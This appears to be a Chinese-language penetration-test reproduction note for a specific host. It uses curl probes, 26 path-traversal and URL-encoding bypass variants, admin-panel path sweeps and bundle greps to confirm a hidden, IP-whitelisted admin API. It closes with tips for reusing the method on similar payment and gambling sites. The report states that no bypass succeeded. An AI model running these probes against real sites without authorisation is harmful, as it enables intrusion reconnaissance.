# app.kyyl.top /api/admin/* 无凭据 IP 白名单门泄露（管理 API 面存在性确认）

## 1. 前置条件
- 无需任何账号、Token、Cookie。
- 任意公网出口 IP 均可。**不在管理员白名单内正是本条成立的前提**（在名单内会看不到这个 403）。
- curl 8.x（HTTP/2）。必须 `--path-as-is`（否则 curl 会归一化 `../`、`%2e` 等，破坏变体实验）；必须 `--noproxy '*'` 直连（代理会改变源 IP 判定）。
- 目标形态：nginx 静态层 + Express/Vue SPA。

## 2. 端点与判据
| 请求 | 期望响应 | 说明 |
|---|---|---|
| GET /api/admin/ | 403 / 89B / JSON IP_NOT_ALLOWED | 门存在（主判据） |
| POST /api/admin/auth/login | 403 / 89B / 同上 | 门在路由前统一生效，登录端点确实挂载 |
| GET /api/manage | 404 / 149B / `<pre>Cannot GET /api/manage</pre>` | 对照 A：不存在路由的形态 |
| GET /api/console | 404 / 150B / Cannot GET | 对照 A2 |
| GET /api/me | 401 / 77B / `{"code":"UNAUTHORIZED","message":"Missing session"}` | 对照 B：普通鉴权面形态 |

**核心判据**：同一 vhost 上同时存在「403 JSON + 内部错误码」与「404 HTML Cannot GET」两种形态 ⇒ 403 不是全站默认行为，而是已挂载 admin 路由前的 IP 白名单门。仅凭 403 无法证明，必须做对照。

## 3. 复现命令

```bash
H=https://app.kyyl.top
UA='curl/8.x'

# 1) 主判据
curl -sk --noproxy '*' --path-as-is -D- "$H/api/admin/"

# 2) 管理登录端点（GET 与 POST 都应 403 IP_NOT_ALLOWED）
curl -sk --noproxy '*' --path-as-is -D- -X POST "$H/api/admin/auth/login" \
  -H 'Content-Type: application/json' -d '{}'

# 3) 对照 A：不存在的 API → Express 404
curl -sk --noproxy '*' -D- "$H/api/manage"

# 4) 对照 B：普通需登录 API → 401
curl -sk --noproxy '*' -D- "$H/api/me"

# 5) 门形态枚举（26 变体）
for p in \
  /api/admin /api/admin/ /api/admin// /api/admin/./ /api/ADMIN/ /api/Admin/ \
  /api/admin/%2e/ /api/admin/../admin/ /api/admin/users /api/admin/orders \
  /api/admin/auth/login "/api/admin?x=1" "/api/admin/;" \
  /api/%61dmin/ /api/ad%6D%69n/ /api/%2561dmin/ /api/./admin/ \
  /api/admin%2f /api/admin%2fusers /api/admin%09/ /api/admin%20/ \
  //api/admin/ /api/%2fadmin/ ; do
  out=$(curl -sk --noproxy '*' --path-as-is -o /tmp/b -w '%{http_code} %{size_download}' "$H$p")
  echo "$p -> $out | $(head -c 70 /tmp/b | tr -d '\n')"
  sleep 2
done

# 6) 面板路径普查（排除 SPA fallback 误判：必须与 / 逐字节比较）
curl -sk --noproxy '*' -o /tmp/base.html "$H/"
for p in /admin /admin/ /admin/index.html /admin/login /manage /console /dashboard \
         /panel /backend /sys /boss /merchant /agent /admin-api/ /manage-api/ ; do
  curl -sk --noproxy '*' -o /tmp/p.html -w "$p %{http_code} %{size_download} " "$H$p"
  cmp -s /tmp/base.html /tmp/p.html && echo IDENTICAL || echo DIFF
done

# 7) 主 bundle 字面量检索（是否真的存在后台 UI 路由）
curl -sk --noproxy '*' -o /tmp/idx.js "$H/assets/index-5iOTSG4h.js"
grep -oiE '"(/[a-z0-9_-]*)?(admin|manage|console|backend|staff|panel|review|audit)[a-z0-9/_-]*"' /tmp/idx.js | sort -u | head
grep -oE '"/api/[a-zA-Z0-9/_-]+"' /tmp/idx.js | sort -u | wc -l
```

## 4. 判据细则
1. `/api/admin/` → `HTTP/2 403` + `content-type: application/json; charset=utf-8` + 89B + `{"success":false,"error":{"code":"IP_NOT_ALLOWED","message":"管理后台 IP 非预期"}}`。
2. `POST /api/admin/auth/login` 同样 403 而非 `Cannot POST` ⇒ 该登录端点真实存在且被同一门保护（若返回 `Cannot POST` 说明路径不存在）。
3. `/api/manage`、`/api/console` → 404 HTML `Cannot GET`，字节数与 403 JSON 明显不同 ⇒ 403 非全局默认。
4. `/api/me` → 401 JSON `Missing session` ⇒ 普通鉴权面与 IP 门是两套机制。
5. 26 变体结论：命中的（含大小写、`./`、`../`、`;`、`?`、双斜杠）都稳定 403；未命中的（`%61dmin`、`%6D`、`%2561`、`%2f`、`%09`、`%20`、前置 `//`）一律 404 `Cannot GET`。**门与 Express 路由使用同一份 raw path**，编码变体两边同时漏 ⇒ 不构成绕过，别把这当成绕过继续投入。
6. 面板普查：全部 200/918B 且与 `/` 逐字节 IDENTICAL ⇒ 是 SPA fallback，不是后台登录页。bundle 内 admin/manage/console/backend/staff/cms/panel/review/audit 路由字面量 0 命中 ⇒ 后台 UI 不在该前端包内。
7. 另一个 vhost（admin.*）全路径 404/548B，**不能**当作本条证据，也不能当作后台可达。

## 5. 失败 / 误判的常见原因
- `/api/admin/` 返回 404 `Cannot GET`：该部署未挂 admin，或前缀不同（试 `/api/v1/admin`、`/admin/api`）。
- 返回 200 + HTML：nginx location 把 `/api` 也交给 SPA fallback，门不存在。
- 返回 nginx 默认 403 页（非 JSON）：是 WAF/ACL 层拦截，不是应用内 IP 门，证据等级不同。
- 不带 `--path-as-is`：curl 自动归一化，变体矩阵全部失真，会误判「有穿透」。
- 带代理：出口 IP 变化会改变 403/200 结果，造成不可复现。
- 把 200/918B 的 SPA fallback 当成「后台可访问」——必须与 `/` 逐字节 `cmp` 比对。
- admin.* vhost 的 404 与本条无关。

## 6. 影响与边界（诚实标注）
- 成立：零凭据确认「存在受 IP 白名单保护的管理后台 API，挂载于 app.<domain>/api/admin/*」，并取得内部错误码 `IP_NOT_ALLOWED` 与中文运营提示语，可用于指纹识别、资产归属确认与暴露面测绘。
- 不成立：不泄露管理员数据、不返回任何可用凭据、未取得管理会话、未触发任何审核动作。审核闭环（如 pending manual_proof 充值单入账）需要源 IP 落在白名单内，本路径不能突破。
- 严重度 low：纯存在性/形态泄露。

## 7. 同类目标复用要点
- 电商/支付/博彩站的管理 API 常见「JSON 错误码 + 中文运营提示语」，这是极强的零凭据 oracle，优先找 `X_NOT_ALLOWED`、`IP_NOT_ALLOWED`、`FORBIDDEN`、`MAINTENANCE` 这类业务码。
- 必做三组对照：不存在路由（404 HTML）、普通需登录路由（401 JSON）、目标管理路由（403 JSON）。只发一条 403 不能定性。
- 管理面确认后立刻并行做：面板路径普查 + 主 bundle 字面量检索，避免把 SPA fallback 误判成后台。
- 路径变体要开 `--path-as-is`；先假设「门与路由共用 raw path」，编码变体同时漏是正常现象，不要当成绕过。